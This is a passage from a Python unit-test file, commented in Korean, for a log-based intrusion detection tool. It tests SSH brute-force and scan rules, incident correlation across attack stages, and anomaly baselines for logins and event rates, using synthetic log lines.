        self.assertEqual(ids(d.process(parse_syslog(f"{bsd(t + 60)} web01 sshd[1]: Accepted password for root "
                                                    f"from 203.0.113.50 port 2 ssh2"))), ["auth.ssh_bruteforce_success"])

    def test_web_and_firewall_windows_use_event_time(self):
        d, out, t = Detector(CFG), [], time.time() - 3 * 86400
        for i in range(8):                                       # 404 가 한 시간에 한 번
            out += d.process(WebParser()(web(f"GET /x{i} HTTP/1.1", 404, when=clf(t + i * 3600))))
        self.assertEqual(out, [])
        for i in range(8):                                       # 같은 줄이 5초 안에
            out += d.process(WebParser()(web(f"GET /y{i} HTTP/1.1", 404, when=clf(t + 86400 + i * 0.5))))
        self.assertIn("web.dir_scan", ids(out))
        d, out = Detector(CFG), []
        for p in range(20, 34):                                  # 막힌 접속이 10분에 한 번
            out += d.process(parse_firewall(f"{bsd(t + (p - 20) * 600)} fw kernel: [UFW BLOCK] IN=eth0 "
                                            f"SRC=192.0.2.77 DST=10.0.0.5 PROTO=TCP DPT={p}"))
        self.assertEqual(out, [])

    def test_explicit_now_still_wins(self):
        d, out = Detector(CFG), []
        for i in range(6):
            ev = parse_syslog(f"{bsd(time.time() - (7 - i) * 86400)} web01 sshd[1]: Failed password for root "
                              f"from 203.0.113.50 port 1 ssh2")
            out += d.process(ev, now=1000.0 + i)
        self.assertIn("auth.ssh_bruteforce", ids(out))


# ====================================================================== 9. 사건 묶기
def _alert(title, cat, sev=2, ip="203.0.113.9", user=None, host="web01"):
    return Alert(rule_id=title, title=title, severity=sev, category=cat, mitre="", src_ip=ip, user=user,
                 host=host, source="test")


class TestIncidentStagesAndLinks(unittest.TestCase):
    def setUp(self):
        self.store = _Store()
        self.eng = Engine({}, self.store, _Null(), _Null())
        self.inc = IncidentTracker(sqlite3.connect(":memory:", check_same_thread=False), threading.RLock(), self.eng)
        self.eng.alert_hooks.append(self.inc.hook)

    def test_every_attack_tactic_has_a_stage(self):
        for tac in sigma.TACTICS:
            self.assertIn(tac, STAGES, tac)
        for cat in ("recon", "web-attack", "network-ids", "credential-access", "execution", "persistence",
                    "privilege-escalation", "defense-evasion", "integrity", "impact"):
            self.assertIn(cat, STAGES, cat)
        self.assertEqual(set(STAGES.values()), set(STAGE_ORDER))

    def test_sigma_tactics_count_toward_escalation(self):
        for cat in ("reconnaissance", "initial-access", "lateral-movement"):
            self.eng.raise_alert(_alert("s-" + cat, cat))
        inc = self.inc.list()[0]
        self.assertEqual(inc["stages"], ["정찰", "초기 침투", "내부 이동"])
        self.assertEqual(inc["escalated"], 1)
        self.assertIn("incident.multistage", [a.rule_id for a in self.store.alerts])

    def test_login_links_local_activity_to_the_intruder(self):
        self.assertIn(self.inc.on_event, self.eng.event_hooks)   # 엔진에 스스로 등록
        self.eng.raise_alert(_alert("스캔", "recon"))
        self.eng.raise_alert(_alert("무차별 대입", "credential-access", 3))
        self.eng.ingest_event(parse_syslog(f"{bsd(time.time() - 5)} web01 sshd-session[1]: Accepted password for "
                                           f"deploy from 203.0.113.9 port 2 ssh2"))
        self.eng.raise_alert(_alert("로그 삭제", "defense-evasion", 3, ip=None, user="deploy"))
        incs = self.inc.list()
        self.assertEqual(len(incs), 1, incs)
        self.assertEqual(incs[0]["key"], "ip:203.0.113.9")
        self.assertEqual(incs[0]["stages"], ["정찰", "계정 탈취", "방어 회피"])
        self.assertEqual(incs[0]["escalated"], 1)
        multi = [a for a in self.store.alerts if a.rule_id == "incident.multistage"]
        self.assertEqual((len(multi), multi[0].src_ip, multi[0].block), (1, "203.0.113.9", False))
        self.assertEqual(len(self.inc.list()), 1)                # 격상 경보도 같은 사건에 붙는다

    def test_no_link_without_login_or_incident(self):
        self.eng.raise_alert(_alert("스캔", "recon"))
        self.eng.raise_alert(_alert("로그 삭제", "defense-evasion", 3, ip=None, user="deploy"))   # 로그인 기록 없음
        self.assertEqual(sorted(i["key"] for i in self.inc.list()), ["ip:203.0.113.9", "user:deploy@web01"])
        # 로그인은 있지만 그 주소로 열린 사건이 없다 → 평소처럼 계정@서버 로 묶는다
        self.inc.note_login("198.51.100.77", "alice", "db01")
        self.eng.raise_alert(_alert("권한 상승", "privilege-escalation", ip=None, user="alice", host="db01"))
        self.assertIn("user:alice@db01", [i["key"] for i in self.inc.list()])
        # 다른 서버의 같은 계정 이름, 실패한 로그인은 잇지 않는다
        self.eng.ingest_event(parse_syslog(f"{bsd(time.time() - 5)} web01 sshd[1]: Failed password for root "
                                           f"from 203.0.113.9 port 2 ssh2"))
        self.assertNotIn(("root", "web01"), self.inc.links)

    def test_links_expire_and_stay_bounded(self):
        self.eng.raise_alert(_alert("스캔", "recon"))
        self.inc.note_login("203.0.113.9", "deploy", "web01", time.time() - self.inc.window - 10)
        self.eng.raise_alert(_alert("로그 삭제", "defense-evasion", 3, ip=None, user="deploy"))
        self.assertIn("user:deploy@web01", [i["key"] for i in self.inc.list()])
        for i in range(LINK_MAX + 500):
            self.inc.note_login("203.0.113.9", f"u{i}", "web01")
        self.assertEqual(len(self.inc.links), LINK_MAX)

    def test_windows_remote_logon_links(self):
        self.eng.raise_alert(_alert("RDP 무차별 대입", "credential-access", 3, ip="203.0.113.4", host="pc1"))
        base = {"Channel": "Security", "Id": 4624, "Host": "pc1"}
        self.eng.ingest_event(parse_winevent({**base, "Data": {"TargetUserName": "kim", "IpAddress": "203.0.113.4",
                                                               "LogonType": "10"}}))
        self.eng.ingest_event(parse_winevent({**base, "Data": {"TargetUserName": "PC1$", "IpAddress": "203.0.113.4",
                                                               "LogonType": "3"}}))
        self.eng.ingest_event(parse_winevent({**base, "Data": {"TargetUserName": "lee", "IpAddress": "127.0.0.1",
                                                               "LogonType": "2"}}))
        self.assertEqual(list(self.inc.links), [("kim", "pc1")])
        self.eng.raise_alert(_alert("서비스 설치", "persistence", 3, ip=None, user="KIM", host="pc1"))
        self.assertEqual([i["key"] for i in self.inc.list()], ["ip:203.0.113.4"])


# ====================================================================== 10. 이상 행위
DAY = 86400
T0 = time.mktime((2026, 11, 2, 10, 0, 0, 0, 0, -1))   # 월요일 10:00 현지 시각


class _Clock:
    def __init__(self, t):
        self.t = t

    def __call__(self):
        return self.t


def ssh_ok(user, ip, ts):
    ev = parse_syslog(f"Dec  2 10:00:00 web01 sshd[1]: Accepted password for {user} from {ip} port 5000 ssh2")
    ev.ts = ts
    return ev


class TestAnomalyBaseline(unittest.TestCase):
    def setUp(self):
        self.clock = _Clock(T0)

    def det(self, **kw):
        return AnomalyDetector(sqlite3.connect(":memory:"), threading.RLock(),
                               {"anomaly": {"learning_days": 7, "save_interval": 1e9, **kw}}, clock=self.clock)

    def test_second_intrusion_from_same_subnet_still_alerts(self):
        d = self.det()
        for i in range(10):
            d.process(ssh_ok("alice", "10.0.0.5", T0 + i * 3600))
        self.clock.t = T0 + 8 * DAY
        t = T0 + 8 * DAY
        self.assertEqual(ids(d.process(ssh_ok("alice", "203.0.113.5", t))), ["anomaly.new_source"])
        self.assertEqual(ids(d.process(ssh_ok("alice", "203.0.113.99", t + 7200))), ["anomaly.new_source"])
        self.assertNotIn("203.0.113.0/24", d.users["alice"]["sources"])
        self.assertEqual(d.users["alice"]["n"], 10)             # 경보를 낸 로그인으로는 시간대도 배우지 않는다
        # 서로 다른 날 세 번째가 되면 그때(경보 뒤에) 평소로 받아들인다
        self.assertEqual(ids(d.process(ssh_ok("alice", "203.0.113.5", t + DAY))), ["anomaly.new_source"])
        self.assertEqual(ids(d.process(ssh_ok("alice", "203.0.113.5", t + 2 * DAY))), ["anomaly.new_source"])
        self.assertEqual(d.process(ssh_ok("alice", "203.0.113.5", t + 3 * DAY)), [])
        self.assertEqual(d.process(ssh_ok("alice", "10.0.0.9", t + 3 * DAY)), [])   # 아는 곳은 계속 조용

    def test_candidates_survive_restart_and_are_bounded(self):
        conn, lock = sqlite3.connect(":memory:"), threading.RLock()
        cfg = {"anomaly": {"learning_days": 0, "save_interval": 1e9, "max_candidates_per_user": 5}}
        d = AnomalyDetector(conn, lock, cfg, clock=self.clock)
        for i in range(40):
            d.process(ssh_ok("bob", f"198.51.{i}.7", T0 + i * 60))
        self.assertLessEqual(len(d.users["bob"]["cand"]), 5)
        d.save()
        d2 = AnomalyDetector(conn, lock, cfg, clock=self.clock)
        self.assertEqual(d2.users["bob"]["cand"], d.users["bob"]["cand"])
        self.assertEqual(ids(d2.process(ssh_ok("bob", "198.51.39.8", T0 + DAY))), ["anomaly.new_source"])

    def test_engine_dedupe_keeps_repeat_alerts_as_one(self):
        d, store = self.det(learning_days=0), _Store()
        eng = Engine({"detection": {"suppress_seconds": 300}}, store, _Null(), _Null())
        eng.add_detector(d)
        for i in range(20):                                      # 같은 주소에서 되풀이 로그인 (5분 안)
            eng.ingest_event(ssh_ok("carol", "203.0.113.5", T0 + i))
        got = [a.rule_id for a in store.alerts]
        self.assertEqual(got.count("anomaly.new_source"), 1)
        self.assertEqual(len(store.bumps), 19)

    def test_round_the_clock_account_has_no_unusual_hour(self):
        d = self.det(learning_days=0, hour_min_logins=20)
        d.process(ssh_ok("svc", "10.0.0.5", T0 - 1))            # 출발지를 미리 알려 둔다 (confirm 은 아래에서)
        d.users["svc"]["sources"]["10.0.0.0/24"] = T0
        out = []
        for k in range(6 * 168):                                 # 6주 동안 매시간 한 번
            out += d.process(ssh_ok("svc", "10.0.0.5", T0 + k * 3600))
        self.assertEqual([a for a in out if a.rule_id == "anomaly.unusual_hour"], [])
        p = d.users["svc"]
        near = p["hours"][5] + p["hours"][4] + p["hours"][6]
        self.assertLess(near / p["n"], d.hour_threshold)        # 예전 식(비율만)으로는 늘 걸리던 값
        self.assertEqual(d._unusual_hour(p, 5)[0], False)

    def test_scattered_small_history_is_not_flagged(self):
        d = self.det(learning_days=0, hour_min_logins=20)
        d.process(ssh_ok("dev", "10.0.0.5", T0 - 1))
        d.users["dev"]["sources"]["10.0.0.0/24"] = T0
        out = []
        for k in range(60):                                      # 37시간 간격: 요일·시간이 계속 바뀐다
            out += d.process(ssh_ok("dev", "10.0.0.5", T0 + k * 37 * 3600))
        self.assertLessEqual(len([a for a in out if a.rule_id == "anomaly.unusual_hour"]), 1)

    def test_habitual_account_is_still_flagged_and_not_taught_at_once(self):
        d = self.det(learning_days=0, hour_min_logins=20)
        d.process(ssh_ok("bob", "10.1.1.1", T0 - 1))
        d.users["bob"]["sources"]["10.1.1.0/24"] = T0
        for w in range(6):
            for day in range(5):                                 # 평일 10시
                self.assertEqual(d.process(ssh_ok("bob", "10.1.1.1", T0 + w * 7 * DAY + day * DAY)), [])
        sun3 = T0 + 6 * 7 * DAY - DAY - 7 * 3600                 # 일요일 03시
        n = d.users["bob"]["n"]
        self.assertEqual(ids(d.process(ssh_ok("bob", "10.1.1.1", sun3))), ["anomaly.unusual_hour"])
        self.assertEqual(ids(d.process(ssh_ok("bob", "10.1.1.1", sun3 + 600))), ["anomaly.unusual_hour"])
        self.assertEqual(d.users["bob"]["n"], n)                 # 경보를 낸 시간대는 바로 배우지 않는다
        self.assertEqual(ids(d.process(ssh_ok("bob", "10.1.1.1", sun3 + 7 * DAY))), ["anomaly.unusual_hour"])
        self.assertEqual(ids(d.process(ssh_ok("bob", "10.1.1.1", sun3 + 14 * DAY))), ["anomaly.unusual_hour"])
        self.assertEqual(d.users["bob"]["n"], n + 3)             # 서로 다른 날 세 번 → 이제 배운다
        self.assertEqual(d.process(ssh_ok("bob", "10.1.1.1", sun3 + 21 * DAY)), [])


class TestAnomalyRateSeasonality(unittest.TestCase):
    MIDNIGHT = time.mktime((2026, 11, 2, 0, 0, 0, 0, 0, -1))

    def feed(self, d, day, hour, minute, n):
        base, out = self.MIDNIGHT + day * DAY + hour * 3600 + minute * 60, []
        for k in range(n):
            out += d.process(Event(source="web", host="h", message="x", raw="x", ts=base + k * 59.0 / max(n, 1)))
        return out

    def run_days(self, d, days, start=0):
        """밤에는 분당 2건, 업무 시간(9~17시)에는 분당 30건. (날짜, 시) 별 급증 경보 수를 돌려준다."""
        hits = {}
        for day in range(start, start + days):
            for hour in range(24):
                for minute in range(60):
                    if self.feed(d, day, hour, minute, 30 if 9 <= hour < 18 else 2):
                        hits[(day, hour)] = hits.get((day, hour), 0) + 1
        return hits

    def det(self, **kw):
        cfg = {"anomaly": {"save_interval": 1e9, "rate_min_events": 20, "rate_z": 4, "rate_cooldown": 900, **kw}}
        return AnomalyDetector(sqlite3.connect(":memory:"), threading.RLock(), cfg, clock=lambda: self.MIDNIGHT)

    def test_morning_ramp_is_not_a_spike_but_real_spikes_are(self):
        old = self.run_days(self.det(rate_hour_warmup_minutes=10 ** 9), 4)   # 시간대 기준을 끈 것 = 예전 동작
        self.assertIn((3, 9), old, "예전 식이라면 나흘째 아침에도 급증으로 걸려야 이 시험이 의미가 있다")
        d = self.det()
        hits = self.run_days(d, 4)
        self.assertEqual({k: v for k, v in hits.items() if k[0] >= 2}, {})     # 이틀 본 뒤로는 아침에 조용
        self.assertEqual(self.feed(d, 4, 3, 0, 2), [])
        self.assertEqual(ids(self.feed(d, 4, 3, 1, 300)), ["anomaly.rate_spike"])   # 새벽 3시의 급증
        d = self.det()
        self.run_days(d, 4)
        for hour in range(10):
            for minute in range(60):
                self.feed(d, 4, hour, minute, 30 if hour >= 9 else 2)
        got = self.feed(d, 4, 10, 0, 600)                                        # 업무 시간 안의 급증
        self.assertEqual(ids(got), ["anomaly.rate_spike"])
        self.assertIn("이 시간대", got[0].description)

    def test_late_backlog_is_not_counted_as_current_rate(self):
        d = self.det()
        self.run_days(d, 1)
        self.assertEqual(self.feed(d, 1, 3, 0, 2), [])
        cur = d.rate["web"]["cur"]
        self.assertEqual(self.feed(d, 0, 3, 0, 500), [])         # 하루 전 로그 500줄을 뒤늦게 읽음
        self.assertEqual(d.rate["web"]["cur"], cur)
        self.assertEqual(ids(self.feed(d, 1, 3, 1, 500)), ["anomaly.rate_spike"])   # 지금 500줄은 급증

    def test_spike_does_not_become_tomorrows_baseline(self):
        d = self.det()
        self.run_days(d, 3)
        for day in (3, 4, 5):                                    # 매일 새벽 3시에 되풀이되는 급증
            for hour in range(24):
                for minute in range(60):
                    n = 30 if 9 <= hour < 18 else 2
                    got = self.feed(d, day, hour, minute, 400 if (hour, minute) == (3, 30) else n)
                    if (hour, minute) == (3, 30):
                        self.assertEqual(ids(got), ["anomaly.rate_spike"], day)
        self.assertEqual(len(d.rate["web"]["h"]), 24)            # 소스마다 24칸만
        d.save()
        self.assertLess(len(json.dumps(d.rate["web"])), 2500)


if __name__ == "__main__":
    unittest.main()
